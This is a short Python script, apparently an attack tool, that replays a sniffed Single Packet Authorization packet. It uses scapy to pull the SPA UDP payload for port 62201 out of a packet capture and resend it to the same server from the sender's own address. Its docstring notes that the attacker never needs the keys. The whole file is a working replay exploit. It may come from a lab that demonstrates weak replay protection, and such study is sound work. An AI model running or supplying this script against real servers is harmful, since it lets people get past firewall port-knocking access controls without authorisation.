#!/usr/bin/env python3
"""Replay a sniffed SPA packet: replay-spa [capture.pcap]

Finds the UDP packet to port 62201 in the capture and sends its payload,
byte for byte, to the same server and port, but from this machine's own
address. The attacker never needs the keys; it just copies the packet.
"""
import sys

from scapy.all import IP, UDP, Raw, rdpcap, send

SPA_PORT = 62201

pcap = sys.argv[1] if len(sys.argv) > 1 else "/captures/spa.pcap"
spa = [p for p in rdpcap(pcap)
       if IP in p and UDP in p and p[UDP].dport == SPA_PORT and Raw in p]
if len(spa) != 1:
    sys.exit(f"replay-spa: expected one SPA packet in {pcap}, found {len(spa)}")

orig = spa[0]
payload = bytes(orig[Raw].load)
print(f"sniffed: {orig[IP].src} -> {orig[IP].dst}:{SPA_PORT}/udp, "
      f"{len(payload)} bytes")
print(f"payload: {payload[:48].decode('ascii', 'replace')}...")
send(IP(dst=orig[IP].dst) / UDP(sport=orig[UDP].sport, dport=SPA_PORT)
     / Raw(load=payload), verbose=False)
print(f"replayed it to {orig[IP].dst}:{SPA_PORT}/udp from this host")
